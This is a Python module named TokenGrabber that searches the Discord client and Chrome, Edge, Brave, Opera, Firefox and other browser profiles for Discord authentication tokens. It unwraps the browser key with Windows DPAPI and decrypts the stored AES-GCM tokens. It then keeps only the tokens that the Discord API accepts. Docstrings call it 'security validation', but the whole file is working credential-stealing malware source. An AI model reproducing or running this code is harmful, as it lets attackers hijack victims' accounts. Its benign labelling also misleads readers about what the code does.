

import os
import json
import re
import base64
import shutil
import platform
from typing import Optional, List
from threading import Thread
import urllib3
import sys
import warnings

# Platform detection
IS_WINDOWS = platform.system() == 'Windows'
IS_MAC = platform.system() == 'Darwin'
IS_LINUX = platform.system() == 'Linux'

try:
    if IS_WINDOWS:
        import win32crypt
    from Crypto.Cipher import AES
    import pyaes
except ImportError:
    # These will be handled by the dependency checker in main.py
    pass

from src.utils.styling import Style

# Completely disable all warnings
warnings.filterwarnings('ignore')
urllib3.disable_warnings()
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Discord:
    """Discord authentication scanner for security validation"""
    httpClient = urllib3.PoolManager(cert_reqs="CERT_NONE")  # Client for HTTP requests
    
    # Cross-platform path detection
    if IS_WINDOWS:
        ROAMING = os.getenv("APPDATA")  # Roaming directory
        LOCALAPPDATA = os.getenv("LOCALAPPDATA")  # Local application data directory
    elif IS_MAC:
        HOME = os.path.expanduser("~")
        ROAMING = os.path.join(HOME, "Library", "Application Support")
        LOCALAPPDATA = os.path.join(HOME, "Library", "Application Support")
    elif IS_LINUX:
        HOME = os.path.expanduser("~")
        ROAMING = os.path.join(HOME, ".config")
        LOCALAPPDATA = os.path.join(HOME, ".config")
    else:
        # Fallback for other systems
        HOME = os.path.expanduser("~")
        ROAMING = HOME
        LOCALAPPDATA = HOME
    
    REGEX = r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}"  # Regular expression for matching tokens
    REGEX_ENC = r"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^\"]*"  # Regular expression for matching encrypted tokens

    @staticmethod
    def GetHeaders(token: str = None) -> dict:
        """Returns headers for making API requests"""
        headers = {
            "content-type": "application/json",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36"
        }
        if token:
            headers["authorization"] = token
        return headers
    
    @staticmethod
    def GetTokens() -> list[str]:
        """Scans system for Discord authentication tokens for security validation"""
        Style.print_info("Starting token search...")
        tokens: list[str] = list()
        threads: list[Thread] = list()

        # Cross-platform browser and Discord paths
        if IS_WINDOWS:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Lightcord": os.path.join(Discord.ROAMING, "Lightcord"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Opera": os.path.join(Discord.ROAMING, "Opera Software", "Opera Stable"),
                "Opera GX": os.path.join(Discord.ROAMING, "Opera Software", "Opera GX Stable"),
                "Chrome": os.path.join(Discord.LOCALAPPDATA, "Google", "Chrome", "User Data"),
                "Microsoft Edge": os.path.join(Discord.LOCALAPPDATA, "Microsoft", "Edge", "User Data"),
                "Brave": os.path.join(Discord.LOCALAPPDATA, "BraveSoftware", "Brave-Browser", "User Data"),
                "Yandex": os.path.join(Discord.LOCALAPPDATA, "Yandex", "YandexBrowser", "User Data"),
                "Vivaldi": os.path.join(Discord.LOCALAPPDATA, "Vivaldi", "User Data"),
                "FireFox": os.path.join(Discord.ROAMING, "Mozilla", "Firefox", "Profiles"),
            }
        elif IS_MAC:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Chrome": os.path.join(Discord.ROAMING, "Google", "Chrome"),
                "Safari": os.path.join(Discord.HOME, "Library", "Safari"),
                "Firefox": os.path.join(Discord.ROAMING, "Firefox", "Profiles"),
                "Opera": os.path.join(Discord.ROAMING, "com.operasoftware.Opera"),
                "Brave": os.path.join(Discord.ROAMING, "BraveSoftware", "Brave-Browser"),
                "Vivaldi": os.path.join(Discord.ROAMING, "Vivaldi"),
                "Microsoft Edge": os.path.join(Discord.ROAMING, "Microsoft Edge"),
            }
        elif IS_LINUX:
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
                "Discord Canary": os.path.join(Discord.ROAMING, "discordcanary"),
                "Discord PTB": os.path.join(Discord.ROAMING, "discordptb"),
                "Chrome": os.path.join(Discord.ROAMING, "google-chrome"),
                "Chromium": os.path.join(Discord.ROAMING, "chromium"),
                "Firefox": os.path.join(Discord.ROAMING, "mozilla", "firefox"),
                "Opera": os.path.join(Discord.ROAMING, "opera"),
                "Brave": os.path.join(Discord.ROAMING, "BraveSoftware", "Brave-Browser"),
                "Vivaldi": os.path.join(Discord.ROAMING, "vivaldi"),
            }
        else:
            # Fallback for unknown systems
            paths = {
                "Discord": os.path.join(Discord.ROAMING, "discord"),
            }

        for name, path in paths.items():
            if os.path.isdir(path):
                Style.print_scanning(f"Checking {name}...")
                if name == "FireFox":
                    t = Thread(target=lambda: Discord._scan_firefox(path, tokens))
                    t.start()
                    threads.append(t)
                else:
                    # Try both methods for each non-Firefox browser
                    t1 = Thread(target=lambda p=path: tokens.extend(Discord.ExtractEncryptedData(p) or []))
                    t1.start()
                    threads.append(t1)
                    
                    t2 = Thread(target=lambda p=path: tokens.extend(Discord.ExtractPlainData(p) or []))
                    t2.start()
                    threads.append(t2)
        
        # Wait for all scanning threads to complete
        for thread in threads:
            thread.join()
        
        # Remove duplicates while preserving order
        unique_tokens = []
        for token in tokens:
            if token not in unique_tokens and token:
                unique_tokens.append(token)
        
        Style.print_info(f"Found {len(unique_tokens)} potential tokens. Validating with Discord API...")

        # Validate tokens against the Discord API - only return valid tokens
        valid_tokens = []
        for token in unique_tokens:
            try:
                r = Discord.httpClient.request(
                    "GET", 
                    "https://discord.com/api/v9/users/@me", 
                    headers=Discord.GetHeaders(token.strip())
                )
                
                if r.status == 200:
                    valid_tokens.append(token.strip())
                    Style.print_success(f"Valid token found")
            except Exception as e:
                Style.print_error(f"Error validating token: {e}")
                continue

        return valid_tokens

    @staticmethod
    def _scan_firefox(path: str, tokens: list):
        """Helper method to scan Firefox profiles"""
        found_tokens = Discord.ScanFirefoxProfiles(path)
        if found_tokens:
            tokens.extend(found_tokens)

    @staticmethod
    def ExtractEncryptedData(path: str) -> list[str]:
        """Extracts encrypted authentication data from browser storage"""
        encryptedTokens = []
        tokens = []
        key = None
        levelDbPaths = []

        try:
            localStatePath = os.path.join(path, "Local State")

            if not os.path.isfile(localStatePath):
                return []

            # Find all leveldb directories
            for root, dirs, _ in os.walk(path):
                for dir in dirs:
                    if dir == "leveldb":
                        levelDbPaths.append(os.path.join(root, dir))

            if not levelDbPaths:
                return []

            # Get the encryption key from Local State
            with open(localStatePath, errors="ignore") as file:
                jsonContent = json.load(file)
            
            key = jsonContent.get('os_crypt', {}).get('encrypted_key')
            if not key:
                return []
                
            # Decode the key
            key = base64.b64decode(key)[5:]  # Remove DPAPI prefix
            
            # Use platform-specific decryption
            try:
                if IS_WINDOWS and 'win32crypt' in globals():
                    key = win32crypt.CryptUnprotectData(key, None, None, None, 0)[1]
                elif IS_MAC:
                    # On Mac, we need to implement keychain access
                    Style.print_warning("Mac keychain decryption not implemented yet")
                    return []
                elif IS_LINUX:
                    # On Linux, Chrome usually stores the key in plaintext or uses a simple encryption
                    Style.print_warning("Linux Chrome decryption not fully implemented yet")
                    return []
                else:
                    Style.print_warning("Platform not supported for token decryption")
                    return []
            except Exception as e:
                Style.print_error(f"Failed to decrypt master key: {e}")
                return []
            
            # Search for encrypted tokens in all leveldb files
            for levelDbPath in levelDbPaths:
                for file in os.listdir(levelDbPath):
                    if file.endswith((".log", ".ldb")):
                        filepath = os.path.join(levelDbPath, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                lines = file.readlines()
                            
                            for line in lines:
                                if line.strip():
                                    matches = re.findall(Discord.REGEX_ENC, line)
                                    for match in matches:
                                        match = match.rstrip("\\")
                                        if "dQw4w9WgXcQ:" in match and match not in encryptedTokens:
                                            try:
                                                # Extract the base64 part after dQw4w9WgXcQ:
                                                encrypted_value = match.split("dQw4w9WgXcQ:")[1]
                                                encrypted_bytes = base64.b64decode(encrypted_value)
                                                encryptedTokens.append(encrypted_bytes)
                                            except Exception as e:
                                                continue
                        except Exception as e:
                            continue
            
            # Decrypt all the tokens
            for token in encryptedTokens:
                try:
                    # AES GCM decryption
                    # First 3 bytes are version info, next 12 bytes are IV/nonce
                    iv = token[3:15]
                    ciphertext = token[15:]
                    cipher = pyaes.AESModeOfOperationGCM(key, iv)
                    decrypted = cipher.decrypt(ciphertext)
                    
                    # Remove the auth tag (last 16 bytes)
                    decrypted = decrypted[:-16].decode(errors="ignore")
                    
                    # Validate the token format
                    if re.fullmatch(Discord.REGEX, decrypted):
                        tokens.append(decrypted)
                except Exception as e:
                    continue
            
            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in ExtractEncryptedData for {path}: {e}")
            return []
    
    @staticmethod
    def ExtractPlainData(path: str) -> list[str]:
        """Extracts unencrypted authentication data from browser storage"""
        tokens = []
        levelDbPaths = []

        try:
            # Find all leveldb directories
            for root, dirs, _ in os.walk(path):
                for dir in dirs:
                    if dir == "leveldb":
                        levelDbPaths.append(os.path.join(root, dir))

            # Search each leveldb directory for raw tokens
            for levelDbPath in levelDbPaths:
                for file in os.listdir(levelDbPath):
                    if file.endswith((".log", ".ldb")):
                        filepath = os.path.join(levelDbPath, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                lines = file.readlines()
                            
                            for line in lines:
                                if line.strip():
                                    matches = re.findall(Discord.REGEX, line.strip())
                                    for match in matches:
                                        match = match.rstrip("\\")
                                        if match not in tokens:
                                            tokens.append(match)
                        except Exception:
                            continue
            
            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in ExtractPlainData for {path}: {e}")
            return []
    
    @staticmethod
    def ScanFirefoxProfiles(path: str) -> list[str]:
        """Scans Firefox profiles for authentication data"""
        tokens = []

        try:
            # Recursively search for sqlite files
            for root, _, files in os.walk(path):
                for file in files:
                    if file.lower().endswith(".sqlite"):
                        filepath = os.path.join(root, file)
                        try:
                            with open(filepath, errors="ignore") as file:
                                content = file.read()
                                matches = re.findall(Discord.REGEX, content)
                                for match in matches:
                                    match = match.rstrip("\\")
                                    if match not in tokens:
                                        tokens.append(match)
                        except Exception:
                            continue

            return tokens
        
        except Exception as e:
            Style.print_error(f"Error in ScanFirefoxProfiles for {path}: {e}")
            return []

class TokenGrabber:
    """Authentication scanner interface for main application"""
    
    def __init__(self):
        pass

    def find_token(self) -> Optional[str]:
        """Find the first valid Discord authentication token"""
        tokens = Discord.GetTokens()
        if tokens:
            # Return the first valid token
            return tokens[0]
        return None
